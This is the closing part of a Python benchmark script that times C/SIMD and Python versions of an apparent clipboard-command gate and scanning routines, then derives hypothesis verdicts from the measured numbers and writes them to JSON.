        iters = 4000 if sz <= 4096 else (1000 if sz <= 16384 else 200)

        # Pure Python fast hint check (_line_lacks_any_cli_hint)
        t0 = time.perf_counter_ns()
        for _ in range(iters):
            hs_gate._line_lacks_any_cli_hint(txt)
        py_hint_ns = (time.perf_counter_ns() - t0) / iters

        # Full Python classify_clipboard_text
        py_full_iters = min(iters, 400 if sz <= 16384 else 60)
        t0 = time.perf_counter_ns()
        for _ in range(py_full_iters):
            hs_gate.classify_clipboard_text(txt)
        py_full_ns = (time.perf_counter_ns() - t0) / py_full_iters

        # Unbatched ctypes call (hs_fast_gate_reject_v2)
        t0 = time.perf_counter_ns()
        for _ in range(iters):
            lib.hs_fast_gate_reject_v2(b, sz)
        c_unbatched_ns = (time.perf_counter_ns() - t0) / iters

        # Batched ctypes call (N=64)
        n_batch = 64
        ptrs = (ctypes.c_char_p * n_batch)(*([b] * n_batch))
        lens = (ctypes.c_size_t * n_batch)(*([sz] * n_batch))
        out_f = (ctypes.c_uint8 * n_batch)()
        b_iters = max(10, iters // n_batch)
        t0 = time.perf_counter_ns()
        for _ in range(b_iters):
            lib.hs_fast_gate_reject_batch(ptrs, lens, n_batch, out_f)
        c_batched_ns = (time.perf_counter_ns() - t0) / (b_iters * n_batch)

        # Raw FFI noop floor
        t0 = time.perf_counter_ns()
        for _ in range(iters):
            lib.ffi_noop_bytes(b, sz)
        ffi_noop_ns = (time.perf_counter_ns() - t0) / iters

        if crossover_single is None and c_unbatched_ns < py_hint_ns:
            crossover_single = sz
        if crossover_batched is None and c_batched_ns < py_hint_ns:
            crossover_batched = sz

        rows.append({
            "size_bytes": sz,
            "py_hint_ns": round(py_hint_ns, 1),
            "py_full_gate_ns": round(py_full_ns, 1),
            "c_unbatched_ctypes_ns": round(c_unbatched_ns, 1),
            "c_batched64_ctypes_ns": round(c_batched_ns, 1),
            "ffi_noop_ns": round(ffi_noop_ns, 1),
            "unbatched_vs_py_hint_speedup": round(py_hint_ns / max(1.0, c_unbatched_ns), 2),
            "batched_vs_py_hint_speedup": round(py_hint_ns / max(1.0, c_batched_ns), 2),
            "unbatched_vs_py_full_speedup": round(py_full_ns / max(1.0, c_unbatched_ns), 2),
        })

    return {
        "crossover_unbatched_vs_py_hint_bytes": crossover_single,
        "crossover_batched64_vs_py_hint_bytes": crossover_batched,
        "sweep": rows,
    }


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------
def main() -> int:
    print("[exp3] Compiling C11/SIMD libraries in temporary directory (/tmp)...")
    with tempfile.TemporaryDirectory(prefix="hearthav_exp3_") as td:
        tmpdir = Path(td)
        libs = compile_variants(tmpdir)
        print("[exp3] Compiled variants:", ", ".join(libs.keys()))

        print("[exp3] Running 3A (H6): Single-pass AC prefilter + selective regex...")
        r3a = run_exp3a(libs)

        print("[exp3] Running 3B (H7a): Fused info-theory + 4-way hist + Friedman IoC...")
        r3b = run_exp3b(libs)

        print("[exp3] Running 3C (H7b): Streaming PELT + Haar + multi-anchor (1/16/64 MiB)...")
        r3c = run_exp3c(libs, tmpdir)

        print("[exp3] Running 3D (H8): HearthShell C11 fast-path clipboard gate...")
        r3d = run_exp3d(libs)

        print("[exp3] Running 3E: FFI crossover sweep (16 B .. 256 KiB)...")
        r3e = run_exp3e(libs)

    # Evaluate honest hypothesis verdicts strictly against measured numbers
    ac_nat = r3a["c_aho_corasick_variants"]["native_avx512"]
    h6_parity_ok = ac_nat["exact_parity_vs_sequential"]
    h6_speedup = ac_nat["speedup_vs_full_sequential"]
    h6_verdict = "ACCEPTED" if (h6_parity_ok and h6_speedup >= 4.0) else ("REVISED" if h6_parity_ok else "REJECTED")

    hist_gib = r3b["hist4_1m_throughput"]["native_avx512"]["throughput_gib_s"]
    fused_speedup = r3b["fused_info_theory_64k_variants"]["native_avx512"]["speedup_vs_py_full"]
    max_num_err = r3b["numerical_parity"]["max_abs_err_all_metrics"]
    stream_64m_sp = r3c["64mib"]["c11_exact_parity"]["speedup_vs_python"]
    stream_64m_div = r3c["64mib"]["c11_exact_parity"]["pelt_localization_div_bytes"]
    h7_ok = (
        fused_speedup >= 30.0
        and hist_gib >= 1.0
        and stream_64m_sp >= 30.0
        and max_num_err < 1e-6
        and stream_64m_div == 0
    )
    h7_verdict = "ACCEPTED" if h7_ok else "REVISED"

    h8_p99_sp = r3d["hybrid_c11_ctypes_plus_py_fallback"]["p99_speedup_non_cli"]
    h8_misc = r3d["hybrid_c11_ctypes_plus_py_fallback"]["misclassifications_vs_python"]
    h8_ok = h8_p99_sp >= 10.0 and h8_misc == 0
    h8_verdict = "ACCEPTED" if h8_ok else ("REVISED" if h8_misc == 0 else "REJECTED")

    payload = {
        "meta": {
            "experiment": "exp3_single_pass_simd_scanning",
            "timestamp_utc": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
            "host_machine": platform.machine(),
            "kernel": platform.release(),
            "python_version": platform.python_version(),
            "compiler": subprocess.check_output(["gcc", "--version"], text=True).splitlines()[0],
            "compile_variants": {k: flags for k, (_, flags) in libs.items()},
            "max_rss_mib": round(resource.getrusage(resource.RUSAGE_SELF).ru_maxrss / 1024.0, 2),
        },
        "exp3a_acg_prefilter": r3a,
        "exp3b_fused_infotheory_ioc": r3b,
        "exp3c_streaming_pelt_haar": r3c,
        "exp3d_hearthshell_fast_gate": r3d,
        "exp3e_ffi_crossover": r3e,
        "verdicts": {
            "H6": {
                "verdict": h6_verdict,
                "speedup_vs_full_sequential": h6_speedup,
                "speedup_vs_py_anchor_loop": ac_nat["speedup_vs_py_anchor_loop"],
                "exact_parity_vs_sequential": h6_parity_ok,
                "gate": ">= 4.0x speedup vs full sequential live ACG regex bank AND 100.00% match parity",
            },
            "H7": {
                "verdict": h7_verdict,
                "fused_64k_speedup_vs_python": fused_speedup,
                "hist4_1m_gib_s": hist_gib,
                "stream_64mib_speedup_vs_python": stream_64m_sp,
                "max_abs_num_err": max_num_err,
                "stream_64mib_pelt_div_bytes": stream_64m_div,
                "gate": ">= 30x speedup, >= 1.0 GiB/s hist+IoC, < 1e-6 numerical error, 0 B PELT divergence",
            },
            "H8": {
                "verdict": h8_verdict,
                "hybrid_non_cli_p99_speedup": h8_p99_sp,
                "native_rejected_p99_speedup": r3d["c11_native_fast_path_only"]["native_p99_speedup_vs_py"],
                "misclassifications": h8_misc,
                "fast_reject_rate_pct": r3d["hybrid_c11_ctypes_plus_py_fallback"]["c_fast_reject_rate_pct"],
                "crossover_unbatched_vs_py_hint_bytes": r3e["crossover_unbatched_vs_py_hint_bytes"],
                "crossover_batched64_vs_py_hint_bytes": r3e["crossover_batched64_vs_py_hint_bytes"],
                "gate": ">= 10x p99 clipboard non-CLI rejection speedup AND 0 misclassifications",
            },
        },
    }

    OUT_JSON.parent.mkdir(parents=True, exist_ok=True)
    OUT_JSON.write_text(json.dumps(payload, indent=2) + "\n", encoding="utf-8")
    print(f"[exp3] Wrote {OUT_JSON}")
    print("[exp3] Verdicts:", json.dumps(payload["verdicts"], indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
